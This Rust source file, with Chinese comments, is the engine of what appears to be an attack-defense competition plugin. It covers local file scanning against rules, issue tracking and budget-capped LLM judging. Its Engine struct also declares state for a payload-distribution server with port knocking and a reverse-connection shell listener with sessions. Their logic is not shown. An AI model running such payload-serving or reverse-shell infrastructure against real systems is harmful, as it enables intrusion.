//! 扫描研判引擎——批次 B（本机扫描链）+ 批次 C（LLM 研判编排）。
//!
//! 编排模型（单写者纪律）：`start_scan` 同步预检（档案/根目录/规则/配置
//! fail-loud）→ spawn 自持 std::thread worker（walk 排序 read_dir → 白名单
//! 豁免 → 强信号/混淆候选立议题幂等 upsert → judge_drain）。drain 与
//! np_start 重入线程共享 judge_mutex——同 MD5 分组一次调用、组间串行，
//! 「并发合并不重复计费」在单线程 drain 内以 md5 分组兑现。
//!
//! 诚实语义四钉（验收 §七.6/§七.7/批次 C）：
//! - **estop 停车**：drain 逐组前置检查 estop → 2s 轮询停车（议题保持
//!   pending 不落 unknown）；宿主 -5 同语义——release 后重试同组；
//! - **预算熔断**：日程 token 保险丝（today ≥ budget>0）→ 该组候选计入
//!   judge_fused 保持待研判（后续组同判）；
//! - **模型未接线**：NotWired → 诚实停整个 drain（继续调只有徒劳）；
//! - **模型失败**：计数继续下一组，议题保持待研判；**解析失败**才落
//!   unknown + 原文留存（那是「研判已发生」的诚实记录）。
//!
//! walk 期间 estop 不停 walk（只读分析零 LLM 零外写——急停冻结的是研判
//! 消耗；研判停车语义见上）。断点续扫刻意不做（计划批次 B 注记）：中断
//! 即重扫——MD5 缓存使重扫低成本；装载 sweep 把残留 running 补记
//! interrupted（诚实不冒充完成）。
//!
//! 操作员最终动作保护：议题 status 只在 pending → analyzed 方向转移
//! （whitelisted 不被扫描研判推翻——加白议题的指纹已进白名单规则增量，
//! 正常路径根本不会产生候选）。

use parking_lot::Mutex;
use regex::Regex;
use serde::Deserialize;
use serde::de::DeserializeOwned;
use std::collections::{BTreeMap, HashMap, VecDeque};
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicBool, AtomicU64, Ordering};
use std::sync::{Arc, OnceLock};

use crate::host_services::HostServices;
use crate::http_client;
use crate::judge::{self, JudgeFail};
use crate::model::{
    ActionDef, ActionRun, ActionRunStep, AnalysisRecord, CAPTURE_CONTENT_BYTES_CAP,
    CS_TEMPLATE_FILE, CacheEntry, Capture, CoreFields, Dataset, ENTRY_HEADERS_CAP,
    ENTRY_NOTE_CHARS_CAP, ENTRY_NOTES_CAP, Entry, EntryProbe, ExfilState, FLAG_ATTEMPTS_CAP,
    FLAG_CONTENT_CHARS_CAP, FingerprintHit, HTTP_BODY_PREVIEW_CHARS_CAP, Issue, JudgeMeta,
    LOCAL_TARGET_ID, LogTailState, MonWatchState, NineFields, PipeDef, PipeRun, PipeRunStep,
    PipeStep, Plan, ProbeFamily, ProbePortTable, ProbeReport, ProbeRow, ReconCommandTable,
    ReconDiff, ReconMarkerTable, ReconSnapshot, SCHEMA_VERSION, ScanRun, Schedule, SensitiveHit,
    SensitiveTable, SubmitChannel, SuspendLedger, TapState, Target, capture_kind, capture_source,
    capture_status, dataset_state, direction, entry_kind, entry_origin, entry_probe_status,
    event_type, face, flag_state, issue_status, marker_match_type, new_id, percent_encode,
    plan_status, probe_status, sanitize_capture_name, scan_status, sched_kind, sensitive_kind,
    source_kind, target_status, verdict,
};
use crate::profile::{Profile, ProfileRegistry, is_excluded, profile_segment};
use crate::rules::{
    MergedRules, append_feedback_rule, feedback_rule, layer, merge, parse_rule_file, rule_sources,
};
use crate::store::{
    ActionRunStore, AnalysisStore, CacheStore, CaptureStore, ChannelStore, DatasetStore, DiagStore,
    EntryStore, EventsStore, FlagStore, IssueStore, PipeRunStore, PlanStore, ProbeStore,
    ReconStore, ScanStore, ScheduleStore, StorePaths, TargetStore, UpsertOutcome, UsageStore,
};
use crate::timeutil::now_ms;

// ---------------------------------------------------------------------------
// 引擎配置（插件自有 config.json 的 scan/judge 段；键缺席全默认）
// ---------------------------------------------------------------------------

/// 引擎配置（`<自有配置目录>/config.json` 的 scan/judge/engine 段；其余键
/// 忽略）。
#[derive(Debug, Clone, Deserialize, Default)]
pub struct EngineConfig {
    #[serde(default)]
    pub scan: ScanCfg,
    #[serde(default)]
    pub judge: JudgeCfg,
    /// 生命周期段（批次二——TTL 老化等引擎级键）。
    #[serde(default)]
    pub engine: EngineLifecycleCfg,
}

/// 引擎生命周期配置（config.json engine 段）。
#[derive(Debug, Clone, Deserialize)]
pub struct EngineLifecycleCfg {
    /// 数据 TTL 老化天数（议题/研判/扫描/缓存/事件按年龄回收；0 = 关）。
    #[serde(default = "default_ttl_days")]
    pub ttl_days: u64,
}

impl Default for EngineLifecycleCfg {
    fn default() -> Self {
        Self {
            ttl_days: default_ttl_days(),
        }
    }
}

fn default_ttl_days() -> u64 {
    14
}

#[derive(Debug, Clone, Deserialize)]
pub struct ScanCfg {
    /// 扫描文件数帽（超帽诚实停 status=capped；0 = 不限）。
    #[serde(default = "default_max_files")]
    pub max_files: u64,
    /// 单文件字节帽（超帽跳过不读）。
    #[serde(default = "default_max_file_bytes")]
    pub max_file_bytes: u64,
    /// 扫描根白名单（归一化前缀；空 = 不限——P1 单操作员本机模式）。
    #[serde(default)]
    pub root_whitelist: Vec<String>,
}

impl Default for ScanCfg {
    fn default() -> Self {
        Self {
            max_files: default_max_files(),
            max_file_bytes: default_max_file_bytes(),
            root_whitelist: Vec::new(),
        }
    }
}

#[derive(Debug, Clone, Deserialize)]
pub struct JudgeCfg {
    /// 单次研判 max_tokens。
    #[serde(default = "default_max_tokens")]
    pub max_tokens: u64,
    /// 单次研判超时毫秒（0 = 宿主默认）。
    #[serde(default = "default_timeout_ms")]
    pub timeout_ms: u64,
    /// 提示词内容截取字节帽。
    #[serde(default = "default_excerpt_bytes")]
    pub excerpt_bytes: u64,
    /// 证据片段字符帽。
    #[serde(default = "default_snippet_cap")]
    pub evidence_snippet_cap: usize,
    /// 日程 token 预算保险丝（0 = 不限）。
    #[serde(default)]
    pub daily_token_budget: u64,
}

impl Default for JudgeCfg {
    fn default() -> Self {
        Self {
            max_tokens: default_max_tokens(),
            timeout_ms: default_timeout_ms(),
            excerpt_bytes: default_excerpt_bytes(),
            evidence_snippet_cap: default_snippet_cap(),
            daily_token_budget: 0,
        }
    }
}

fn default_max_files() -> u64 {
    2000
}
fn default_max_file_bytes() -> u64 {
    1_048_576
}
fn default_max_tokens() -> u64 {
    1024
}
fn default_timeout_ms() -> u64 {
    120_000
}
fn default_excerpt_bytes() -> u64 {
    8192
}
fn default_snippet_cap() -> usize {
    120
}

impl EngineConfig {
    /// 从插件自有 config.json 全文解析（缺席键全默认；损坏 = honest Err
    /// ——np_init 已验对象形态，运行期再损坏属外因，loud 可修）。
    pub fn parse(raw: &str) -> Result<Self, String> {
        let v: serde_json::Value = serde_json::from_str(raw.trim_start_matches('\u{feff}'))
            .map_err(|e| format!("引擎配置解析失败: {e}"))?;
        serde_json::from_value(v).map_err(|e| format!("引擎配置键非法: {e}"))
    }

    pub fn load(config_dir: &Path) -> Result<Self, String> {
        let path = config_dir.join("config.json");
        match std::fs::read_to_string(&path) {
            Ok(raw) => Self::parse(&raw),
            Err(_) if !path.exists() => Ok(Self::default()),
            Err(e) => Err(format!("引擎配置读取失败 {}: {e}", path.display())),
        }
    }
}

// ---------------------------------------------------------------------------
// 候选与运行句柄
// ---------------------------------------------------------------------------

/// 候选（drain 的输入单元；walk 产，md5 分组消费）。
#[derive(Debug, Clone)]
pub struct Candidate {
    pub issue_id: String,
    pub rel: String,
    pub md5: String,
    pub layer: String,
    pub rule_id: String,
    pub suggestion: String,
    pub evidence: Option<(u64, String)>,
    pub excerpt: String,
    pub excerpt_truncated: bool,
}

/// 运行中扫描句柄（cancel 旗标 + 实时统计镜像）。
pub struct RunningScan {
    pub run: ScanRun,
    pub cancel: Arc<AtomicBool>,
}

// ---------------------------------------------------------------------------
// 引擎本体
// ---------------------------------------------------------------------------

pub struct Engine {
    pub host: &'static HostServices,
    config_dir: Option<PathBuf>,
    data_dir: Option<PathBuf>,
    /// 急停旗标（与 PluginState.emergency 同一 Arc——np_emergency_stop 置位）。
    pub estop: Arc<AtomicBool>,
    issues: Arc<Mutex<IssueStore>>,
    scans: Arc<ScanStore>,
    analyses: Arc<AnalysisStore>,
    cache: Arc<Mutex<CacheStore>>,
    usage: Arc<Mutex<UsageStore>>,
    /// 目标注册表（批次二——数据集内隔离，随 attack 树生灭）。
    targets: Mutex<TargetStore>,
    /// 数据集状态（D5 赛后闸真相源）。
    dataset: Mutex<DatasetStore>,
    /// 关键事件文件（D2 外溢桥消费——append 内部自互斥）。
    events: EventsStore,
    /// 当前目标上下文（首页选定——会话级内存态，重启回本机）。
    current_target: Mutex<String>,
    /// 最近一次 TTL 老化投影（status 消费）。
    last_sweep: Mutex<Option<serde_json::Value>>,
    /// 装载期诚实注记（缓存/账本重建、重入研判结果等——status 投影）。
    startup_notes: Arc<Mutex<Vec<String>>>,
    running: Arc<Mutex<Option<RunningScan>>>,
    /// drain 互斥（scan worker vs 重入线程）。
    judge_mutex: Arc<Mutex<()>>,
    /// 一次一扫描互斥闸。
    scanning: Arc<AtomicBool>,
    /// 流水线运行实例取消句柄（run_id → cancel 旗标——pipe_cancel 置位，
    /// worker 步进间检查；终态移除）。
    pipe_active: Mutex<std::collections::BTreeMap<String, Arc<AtomicBool>>>,
    /// 调度表 mtime 缓存（tick 1s 高频——mtime 未变不重读；引擎回写后失效）。
    sched_cache: Mutex<Option<(std::time::SystemTime, Vec<Schedule>)>>,
    /// 计划表 mtime 缓存（同上）。
    plans_cache: Mutex<Option<(std::time::SystemTime, Vec<Plan>)>>,
    /// 调度重臂面（sched_id → 毫秒；进程内存态——两型语义按 kind 分）：
    /// interval 型 = 重臂锚点（装载/启用时刻——装载即重臂，历史欠账不补）；
    /// round_anchored 型 = 闸拒挂起点（计划闸拒绝后到下轮起点前不再判定
    /// ——账本回写失败时的内存兜底，防逐 tick 重判风暴）。
    sched_rearm: Mutex<BTreeMap<String, u64>>,
    /// 事件型待发队列（sched_id → 入队毫秒——probe 重置疑似入队，tick
    /// 出队统一过闸发车）。
    sched_pending: Mutex<BTreeMap<String, u64>>,
    /// 调度器暂停原因投影（空串 = 运行中——estop/赛后暂停原因；status 与
    /// schedule_list 消费）。
    sched_pause: Mutex<String>,
    /// tick 周期毫秒（生产 1000；测试注入小值或直接同步调 sched_tick）。
    pub sched_tick_ms: AtomicU64,
    /// 载荷分发监听器（批次 D——supervisor 线程维护；estop/停服 drop；
    /// None = 未监听。nonblocking accept 泵）。
    payload_listener: Mutex<Option<std::net::TcpListener>>,
    /// 敲门开放窗口（peer IP → 到期毫秒；进程内存态——重启后需重新敲门，
    /// 诚实边界）。
    knock_windows: Mutex<BTreeMap<std::net::IpAddr, u64>>,
    /// 分发服务绑定错误投影（一次性注记——bind 失败 status 可见，成功清除）。
    payload_bind_err: Mutex<Option<String>>,
    /// supervisor 轮询毫秒（生产 300；测试直接同步调 payload_server_tick）。
    pub payload_tick_ms: AtomicU64,
    /// 情报库 mtime 缓存（intel.json 手编热重载——同 plans/schedules 口径）。
    intel_cache: Mutex<Option<(std::time::SystemTime, Vec<crate::model::IntelEntry>)>>,
    /// 分发服务状态文件 mtime 缓存（supervisor tick 读欲态用；写臂失效）。
    payload_state_cache: Mutex<Option<(std::time::SystemTime, crate::model::PayloadServerState)>>,
    /// np_start 重入幂等。
    start_guard: OnceLock<()>,
    /// 宿主 LLM 调用计数（观测面）。
    pub llm_calls: AtomicU64,
    /// 文件监控巡逻线程轮询毫秒（生产 1000；测试直接同步调 defmon_tick）。
    pub defmon_tick_ms: AtomicU64,
    /// 巡逻欲态文件 mtime 缓存（watch.json——同 payload_state_cache 口径）。
    defmon_state_cache: Mutex<Option<(std::time::SystemTime, MonWatchState)>>,
    /// 巡逻下次到期毫秒（0 = 立即——启用/装载即重臂语义）。
    defmon_due: Mutex<u64>,
    /// 最近巡逻周期投影（watch 线程写——mon_status 消费；进程内存态）。
    defmon_last: Mutex<Option<serde_json::Value>>,
    /// 日志监听欲态文件 mtime 缓存（logtail.json）。
    logtail_state_cache: Mutex<Option<(std::time::SystemTime, LogTailState)>>,
    /// 日志 tail 偏移表（进程内存态——停用清空，重启 tail-only 重起步）。
    logtail_offsets: Mutex<HashMap<String, u64>>,
    /// 日志收割累计行数（观测面）。
    pub logtail_rows: AtomicU64,
    /// tap 欲态文件 mtime 缓存（tap.json）。
    tap_state_cache: Mutex<Option<(std::time::SystemTime, TapState)>>,
    /// tap 监听句柄（Some = 已绑定；停用/estop/换参摘除）。
    tap_listener: Mutex<Option<std::net::TcpListener>>,
    /// tap 受理连接累计（观测面）。
    pub tap_conns: AtomicU64,
    /// tap 摘要累计（观测面）。
    pub tap_digests: AtomicU64,
    /// 外流告警欲态文件 mtime 缓存（exfil.json）。
    exfil_state_cache: Mutex<Option<(std::time::SystemTime, ExfilState)>>,
    /// 外流同内容去重表（内容 md5 → 最近命中毫秒；跨臂共享，窗口内静默）。
    exfil_seen: Mutex<HashMap<String, u64>>,
    /// 外流命中累计（观测面）。
    pub exfil_hits: AtomicU64,
    /// 挂起清单文件 mtime 缓存（suspends.json——到期自动恢复调度读）。
    suspends_cache: Mutex<Option<(std::time::SystemTime, SuspendLedger)>>,
    /// 哨兵台账文件 mtime 缓存（assets.json——自愈 sweep 高频读）。
    assets_cache: Mutex<Option<(std::time::SystemTime, crate::model::AssetsLedger)>>,
    /// 回连监听器（cshell——supervisor 线程维护；estop/停用 drop；None =
    /// 未监听。nonblocking accept 泵 + 握手独立线程）。
    cs_listener: Mutex<Option<std::net::TcpListener>>,
    /// 回连监听绑定错误投影（一次性注记——bind 失败 cs_status 可见，成功清除）。
    cs_bind_err: Mutex<Option<String>>,
    /// 回连 supervisor 轮询毫秒（生产 300；测试直接同步调 cs_server_tick）。
    pub cs_tick_ms: AtomicU64,
    /// 回连监听状态文件 mtime 缓存（cshell.json）。
    cs_state_cache: Mutex<Option<(std::time::SystemTime, crate::model::CsServerState)>>,
    /// 在册回连会话（进程内存态——活连接资源不落盘）。
    pub cs_sessions: Mutex<Vec<Arc<cshell::CsSession>>>,
    /// 在途握手数（并发帽）。
    cs_handshakes: AtomicU64,
    /// 受理累计（入册序单调源——cs_wait 基线判新）。
    pub cs_accepted: AtomicU64,
    /// 拒绝累计（诊断面）。
    pub cs_rejected: AtomicU64,
    /// 最近一次拒绝原因（`reason@peer`——诊断面）。
    cs_reject_last: Mutex<Option<String>>,
    /// 回连监听状态读取错误投影（一次性注记——读失败不停在位监听，读取
    /// 恢复即清；bind 失败走 cs_bind_err，两族分开不互斥）。
    cs_state_err: Mutex<Option<String>>,
}

impl Engine {
    pub fn new(
        host: &'static HostServices,
        config_dir: Option<PathBuf>,
        data_dir: Option<PathBuf>,
        estop: Arc<AtomicBool>,
    ) -> Arc<Self> {
        let mut notes = Vec::new();
        let (issues, cache, usage, scans, analyses, targets, dataset, events) = match &data_dir {
            Some(d) => {
                let p = StorePaths::new(d);
                if let Err(e) = p.ensure() {
                    notes.push(e);
                }
                let (c, cn) = CacheStore::load(&p.cache_file());
                notes.extend(cn);
                let (u, un) = UsageStore::load(&p.usage_file());
                notes.extend(un);
                let (t, tn) = TargetStore::load(&p.targets_file());
                notes.extend(tn);
                let (ds, dn) = DatasetStore::load(&p.dataset_file());
                notes.extend(dn);
                let ev = EventsStore::load(p.events_file(), p.events_rotated_file());
                let issues = IssueStore::load(&p.issues_dir());
                notes.extend(issue_load_notes(&issues));
                (
                    issues,
                    c,
                    u,
                    ScanStore::new(&p.scans_dir()),
                    AnalysisStore::new(&p.analysis_dir()),
                    t,
                    ds,
                    ev,
                )
            }
            None => {
                // 未接线：空库构造（动作面诚实报错），不炸 np_init。
                (
                    IssueStore::load(Path::new("__unwired_issues__")),
                    CacheStore::load(Path::new("__unwired_cache__")).0,
                    UsageStore::load(Path::new("__unwired_usage__")).0,
                    ScanStore::new(Path::new("__unwired_scans__")),
                    AnalysisStore::new(Path::new("__unwired_analysis__")),
                    TargetStore::load(Path::new("__unwired_targets__")).0,
                    DatasetStore::load(Path::new("__unwired_dataset__")).0,
                    EventsStore::load(
                        PathBuf::from("__unwired_events__.jsonl"),
                        PathBuf::from("__unwired_events__.1.jsonl"),
                    ),
                )
            }
        };
        Arc::new(Self {
            host,
            config_dir,
            data_dir,
            estop,
            issues: Arc::new(Mutex::new(issues)),
            scans: Arc::new(scans),
            analyses: Arc::new(analyses),
            cache: Arc::new(Mutex::new(cache)),
            usage: Arc::new(Mutex::new(usage)),
            targets: Mutex::new(targets),
            dataset: Mutex::new(dataset),
            events,
            current_target: Mutex::new(LOCAL_TARGET_ID.to_string()),
            last_sweep: Mutex::new(None),
            startup_notes: Arc::new(Mutex::new(notes)),
            running: Arc::new(Mutex::new(None)),
            judge_mutex: Arc::new(Mutex::new(())),
            scanning: Arc::new(AtomicBool::new(false)),
            pipe_active: Mutex::new(std::collections::BTreeMap::new()),
            sched_cache: Mutex::new(None),
            plans_cache: Mutex::new(None),
            sched_rearm: Mutex::new(BTreeMap::new()),
            sched_pending: Mutex::new(BTreeMap::new()),
            sched_pause: Mutex::new(String::new()),
            sched_tick_ms: AtomicU64::new(1000),
            payload_listener: Mutex::new(None),
            knock_windows: Mutex::new(BTreeMap::new()),
            payload_bind_err: Mutex::new(None),
            payload_tick_ms: AtomicU64::new(300),
            intel_cache: Mutex::new(None),
            payload_state_cache: Mutex::new(None),
            start_guard: OnceLock::new(),
            llm_calls: AtomicU64::new(0),
            defmon_tick_ms: AtomicU64::new(1000),
            defmon_state_cache: Mutex::new(None),
            defmon_due: Mutex::new(0),
            defmon_last: Mutex::new(None),
            logtail_state_cache: Mutex::new(None),
            logtail_offsets: Mutex::new(HashMap::new()),
            logtail_rows: AtomicU64::new(0),
            tap_state_cache: Mutex::new(None),
            tap_listener: Mutex::new(None),
            tap_conns: AtomicU64::new(0),
            tap_digests: AtomicU64::new(0),
            exfil_state_cache: Mutex::new(None),
            exfil_seen: Mutex::new(HashMap::new()),
            exfil_hits: AtomicU64::new(0),
            suspends_cache: Mutex::new(None),
            assets_cache: Mutex::new(None),
            cs_listener: Mutex::new(None),
            cs_bind_err: Mutex::new(None),
            cs_tick_ms: AtomicU64::new(300),
            cs_state_cache: Mutex::new(None),
            cs_sessions: Mutex::new(Vec::new()),
            cs_handshakes: AtomicU64::new(0),
            cs_accepted: AtomicU64::new(0),
            cs_rejected: AtomicU64::new(0),
            cs_reject_last: Mutex::new(None),
            cs_state_err: Mutex::new(None),
        })
    }

    fn require_data_dir(&self) -> Result<StorePaths, String> {
        self.data_dir
            .as_ref()
            .map(|d| StorePaths::new(d.as_path()))
            .ok_or_else(|| {
                "插件数据目录未接线（宿主 get_plugin_data_dir 缺席）——引擎不可用".to_string()
            })
    }

    fn require_config_dir(&self) -> Result<&Path, String> {
        self.config_dir
            .as_deref()
            .ok_or_else(|| "插件配置目录未接线——引擎不可用".to_string())
    }

    // -----------------------------------------------------------------------
    // 规则与提示词装载
    // -----------------------------------------------------------------------

    /// 四源规则合并（缺席源跳过；存在但损坏 fail-loud）。
    pub fn load_rules(&self, profile_id: &str, f: &str, dir: &str) -> Result<MergedRules, String> {
        let cfg = self.require_config_dir()?;
        let mut files = Vec::new();
        for p in rule_sources(cfg, profile_id, f, dir) {
            if !p.exists() {
                continue;
            }
            let raw = std::fs::read_to_string(&p)
                .map_err(|e| format!("规则文件读取失败 {}: {e}", p.display()))?;
            let name = p
                .file_name()
                .and_then(|n| n.to_str())
                .unwrap_or("?")
                .to_string();
            let parsed = parse_rule_file(&raw, &name)?;
            files.push((name, parsed));
        }
        merge(&files)
    }

    /// 方向提示词数据文件（`prompts/<direction>.md`；缺席 = None——调用方
    /// 注记后仍可研判，任务段与输出格式段自带底线语境）。
    pub fn load_direction_prompt(&self, dir: &str) -> Result<Option<String>, String> {
        let cfg = self.require_config_dir()?;
        let p = cfg.join("prompts").join(format!("{dir}.md"));
        if !p.exists() {
            return Ok(None);
        }
        std::fs::read_to_string(&p)
            .map(Some)
            .map_err(|e| format!("提示词读取失败 {}: {e}", p.display()))
    }

    // -----------------------------------------------------------------------
    // scan_start / cancel / np_start 重入
    // -----------------------------------------------------------------------

    /// 发起扫描（同步预检 → spawn worker）。返回 scan_id。
    pub fn start_scan(self: &Arc<Self>, profile_id: Option<&str>) -> Result<String, String> {
        self.require_data_dir()?;
        if self.estop.load(Ordering::SeqCst) {
            return Err("急停冻结中——先释放急停再发起扫描".to_string());
        }
        if self.scanning.swap(true, Ordering::SeqCst) {
            return Err(
                "引擎忙（已有扫描进行中或数据集手术中——同引擎互斥）——先 scan_cancel 或稍后重试"
                    .to_string(),
            );
        }
        // 赛后闸（调度类动作——归档/边界已过诚实拒）。
        if let Err(e) = self.ensure_match_live() {
            self.scanning.store(false, Ordering::SeqCst);
            return Err(e);
        }
        // 文件级扫描硬闸：只认本机目标（远端目标侦察批次三接线）。
        let target_id = self.current_target.lock().clone();
        if target_id != LOCAL_TARGET_ID {
            self.scanning.store(false, Ordering::SeqCst);
            return Err(format!(
                "文件级扫描只支持本机目标（当前目标 {target_id} 非本机——远端目标走侦察面，批次三接线）"
            ));
        }
        // TTL 老化 sweep（best-effort——失败注记不阻扫描）。
        if let Err(e) = self.sweep_ttl() {
            self.startup_notes
                .lock()
                .push(format!("扫描前 TTL 老化失败（留册下轮重试）: {e}"));
        }
        // 预检（失败要还闸）。
        let (run, profile, rules, prompt_text, config) =
            match self.prepare_scan(profile_id, &target_id) {
                Ok(x) => x,
                Err(e) => {
                    self.scanning.store(false, Ordering::SeqCst);
                    return Err(e);
                }
            };
        let scan_id = run.scan_id.clone();
        let cancel = Arc::new(AtomicBool::new(false));
        if let Err(e) = self.scans.save(&run) {
            // 失败要还闸（否则闸位永漏——此后每次扫描都被判「引擎忙」）。
            self.scanning.store(false, Ordering::SeqCst);
            return Err(e);
        }
        *self.running.lock() = Some(RunningScan {
            run: run.clone(),
            cancel: cancel.clone(),
        });
        let engine = Arc::clone(self);
        let spawned = std::thread::Builder::new()
            .name(format!("gouchen-scan-{scan_id}"))
            .spawn(move || {
                engine.scan_worker(run, profile, rules, prompt_text, config, cancel);
            });
        if let Err(e) = spawned {
            self.scanning.store(false, Ordering::SeqCst);
            *self.running.lock() = None;
            return Err(format!("扫描线程启动失败: {e}"));
        }
        Ok(scan_id)
    }

    /// 扫描预检：配置/档案/根目录/白名单/规则合并。target_id = 发起时的
    /// 当前目标（start_scan 已闸成本机——远端目标扫描硬闸拒绝）。返回
    /// worker 全套输入。
    fn prepare_scan(
        &self,
        profile_id: Option<&str>,
        target_id: &str,
    ) -> Result<(ScanRun, Profile, MergedRules, String, EngineConfig), String> {
        let cfg_dir = self.require_config_dir()?;
        let config = EngineConfig::load(cfg_dir)?;
        let profile = ProfileRegistry::new(cfg_dir).resolve(profile_id)?;
        let root_norm = resolve_scan_root(&profile, &config)?;
        let rules = self.load_rules(&profile.profile_id, face::ATTACK, direction::WEB)?;
        let prompt_text = self
            .load_direction_prompt(direction::WEB)?
            .unwrap_or_default();
        let mut run = ScanRun::new(&profile.profile_id, &root_norm);
        run.target_id = target_id.to_string();
        if rules.compiled.is_empty() {
            run.notes
                .push("规则集为空（四源全部缺席）——本轮将零候选".to_string());
        }
        if prompt_text.is_empty() {
            run.notes
                .push("方向提示词缺席（prompts/web.md）——研判走底线语境".to_string());
        }
        Ok((run, profile, rules, prompt_text, config))
    }

    /// worker 全程（线程入口）：walk → drain → 收尾。
    fn scan_worker(
        self: &Arc<Self>,
        mut run: ScanRun,
        profile: Profile,
        rules: MergedRules,
        prompt_text: String,
        config: EngineConfig,
        cancel: Arc<AtomicBool>,
    ) {
        let candidates = self.walk(&mut run, &profile, &rules, &config, &cancel);
        self.mirror_running(&run);
        self.judge_drain(
            &mut run,
            &profile,
            &rules,
            &prompt_text,
            &config,
            candidates,
            &cancel,
        );
        let final_status = if cancel.load(Ordering::SeqCst) {
            scan_status::CANCELLED
        } else if run.status == scan_status::CAPPED {
            scan_status::CAPPED
        } else {
            scan_status::COMPLETED
        };
        run.status = final_status.to_string();
        run.finished_ms = Some(now_ms());
        let _ = self.scans.save(&run);
        // 收尾序不变量：**终态对观察者可见 ⇔ 扫描闸已还**。scan_status 恒先看
        // running 槽（镜像态恒 running）——清槽与还闸必须在同一把 running 锁
        // 内完成。清槽先于还闸、且锁不覆盖到还闸的话，轮询方看到 completed
        // 后紧接的 scan_start / dataset_init 会撞上「引擎忙」的假拒绝。
        {
            let mut slot = self.running.lock();
            // 仅当仍是本扫描才清（防后来者误清）。
            if slot.as_ref().map(|r| r.run.scan_id.as_str()) == Some(run.scan_id.as_str()) {
                *slot = None;
            }
            self.scanning.store(false, Ordering::SeqCst);
        }
    }

    /// running 镜像刷新（status 轮询的实时统计来源）。
    fn mirror_running(&self, run: &ScanRun) {
        let mut slot = self.running.lock();
        if let Some(rs) = slot.as_mut()
            && rs.run.scan_id == run.scan_id
        {
            rs.run.stats = run.stats.clone();
            rs.run.notes = run.notes.clone();
        }
    }

    /// 目录行走：BFS 显式排序（read_dir 结果排序——跨平台顺序确定）、不跟
    /// 符号链接、排除前缀、文件数帽、单文件帽。命中候选立议题（幂等 upsert）
    /// 并收集进候选表（保持访问序）。
    fn walk(
        &self,
        run: &mut ScanRun,
        profile: &Profile,
        rules: &MergedRules,
        config: &EngineConfig,
        cancel: &AtomicBool,
    ) -> Vec<Candidate> {
        let mut candidates = Vec::new();
        let mut queue: VecDeque<PathBuf> = VecDeque::new();
        queue.push_back(PathBuf::from(&run.root));
        let mut noted_symlink = false;
        while let Some(dir) = queue.pop_front() {
            if cancel.load(Ordering::SeqCst) {
                run.notes.push("取消旗标命中——行走终止".to_string());
                return candidates;
            }
            let Ok(rd) = std::fs::read_dir(&dir) else {
                run.notes.push(format!(
                    "目录不可读（跳过）: {}",
                    crate::model::norm_rel(&dir)
                ));
                continue;
            };
            let mut entries: Vec<std::fs::DirEntry> = rd.filter_map(|e| e.ok()).collect();
            entries.sort_by_key(|e| e.file_name());
            for entry in entries {
                let Ok(ft) = entry.file_type() else { continue };
                let path = entry.path();
                if ft.is_symlink() {
                    if !noted_symlink {
                        run.notes.push("含符号链接——不跟（安全纪律）".to_string());
                        noted_symlink = true;
                    }
                    continue;
                }
                if ft.is_dir() {
                    queue.push_back(path);
                    continue;
                }
                // 文件数帽（0 = 不限）。
                if config.scan.max_files > 0 && run.stats.files_seen >= config.scan.max_files {
                    run.status = scan_status::CAPPED.to_string();
                    run.notes.push(format!(
                        "文件数帽触顶（{}）——诚实停；重扫走 MD5 缓存低成本",
                        config.scan.max_files
                    ));
                    return candidates;
                }
                run.stats.files_seen += 1;
                let rel_full = match path.strip_prefix(&run.root) {
                    Ok(p) => crate::model::norm_rel(p),
                    Err(_) => continue,
                };
                if is_excluded(&rel_full, &profile.exclude_prefixes) {
                    run.stats.excluded += 1;
                    continue;
                }
                // 单文件帽。
                let size = entry.metadata().map(|m| m.len()).unwrap_or(u64::MAX);
                if size > config.scan.max_file_bytes {
                    run.stats.skipped_too_big += 1;
                    continue;
                }
                let bytes = match std::fs::read(&path) {
                    Ok(b) => b,
                    Err(_) => {
                        run.notes.push(format!("文件不可读（跳过）: {rel_full}"));
                        continue;
                    }
                };
                run.stats.files_scanned += 1;
                let md5 = crate::model::md5_hex(&bytes);
                let content = String::from_utf8_lossy(&bytes).into_owned();
                // 白名单豁免（命中即不立议题）。
                if rules.whitelist_hit(&rel_full, &md5, &content) {
                    run.stats.whitelist_hits += 1;
                    continue;
                }
                let (layer_hit, rule) = if let Some(r) = rules.strong_hit(&rel_full, &md5, &content)
                {
                    (layer::STRONG, r)
                } else if let Some(r) = rules.obfuscation_hit(&rel_full, &md5, &content) {
                    (layer::OBFUSCATION, r)
                } else {
                    continue;
                };
                // 证据采集（content 型规则；md5/path 型无行级证据）。
                let evidence = rule.first_hit_evidence(&content, config.judge.evidence_snippet_cap);
                let (excerpt, excerpt_truncated) =
                    make_excerpt(&content, config.judge.excerpt_bytes as usize);
                // 幂等立议题（归属 = 发起时当前目标）。
                let outcome = {
                    let mut store = self.issues.lock();
                    store.upsert(
                        &run.target_id,
                        &rel_full,
                        &rule.rule.id,
                        layer_hit,
                        &md5,
                        &run.scan_id,
                    )
                };
                let (issue_id, is_new) = match outcome {
                    Ok(UpsertOutcome::Created(id)) => (id, true),
                    Ok(UpsertOutcome::Updated { issue_id, .. }) => {
                        run.stats.issues_updated += 1;
                        (issue_id, false)
                    }
                    Err(e) => {
                        run.notes.push(format!("议题落盘失败 {rel_full}: {e}"));
                        continue;
                    }
                };
                if is_new {
                    run.stats.issues_new += 1;
                }
                candidates.push(Candidate {
                    issue_id,
                    rel: rel_full,
                    md5,
                    layer: layer_hit.to_string(),
                    rule_id: rule.rule.id.clone(),
                    suggestion: rule.rule.suggestion.clone().unwrap_or_default(),
                    evidence,
                    excerpt,
                    excerpt_truncated,
                });
                // 里程碑落盘（中断后 running 残留诚实补记，统计镜像尽力而为）。
                if run.stats.files_seen.is_multiple_of(200) {
                    self.mirror_running(run);
                    let _ = self.scans.save(run);
                }
            }
        }
        candidates
    }

    // -----------------------------------------------------------------------
    // judge_drain（研判编排核心——scan worker 与重入线程共用）
    // -----------------------------------------------------------------------

    /// 研判 drain：候选按 md5 分组（组内一次调用共享结论——不重复计费），
    /// 逐组 [estop 停车 → 预算熔断 → 缓存查 → 强信号直出 / LLM]。
    /// 结束时按「总候选 − 已结论」诚实计算 judge_pending。
    /// 参数面是流水线各阶段的输入集（run/profile/rules/prompt/config/
    /// candidates/cancel 各归各阶段）——收进 context struct 是批次二重构
    /// 选项，P1 保持阶段签名直读。
    ///
    /// 互斥边界：本函数 =「取研判互斥锁 + 调本体」。**持锁方要覆盖锁外的
    /// 写盘副作用时调 `judge_drain_locked`**（issue_rejudge：缓存失效也在
    /// 锁内）——parking_lot 锁不可重入，持锁后再进本函数会自锁。
